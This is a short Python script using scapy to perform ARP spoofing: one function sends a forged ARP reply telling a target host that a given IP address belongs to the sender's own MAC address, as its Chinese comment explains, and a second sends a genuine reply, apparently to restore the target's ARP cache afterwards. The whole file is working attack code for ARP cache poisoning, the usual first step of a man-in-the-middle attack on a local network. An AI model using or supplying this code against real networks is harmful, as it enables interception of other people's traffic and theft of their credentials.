from scapy.all import ARP, Ether, sendp

ARP_REPLY = 2


def send_fake_reply(iface: str, who_ip: str, who_mac: str, claim_ip: str) -> None:
    # hwsrc 留空＝本機 MAC：who 會以為 claim_ip 在本機
    fake_reply = ARP(op=ARP_REPLY, psrc=claim_ip, pdst=who_ip, hwdst=who_mac)
    sendp(Ether(dst=who_mac) / fake_reply, iface=iface, verbose=False)


def send_true_reply(iface: str, who_ip: str, who_mac: str, claim_ip: str, claim_mac: str) -> None:
    true_reply = ARP(op=ARP_REPLY, hwsrc=claim_mac, psrc=claim_ip, pdst=who_ip, hwdst=who_mac)
    sendp(Ether(dst=who_mac) / true_reply, iface=iface, verbose=False)
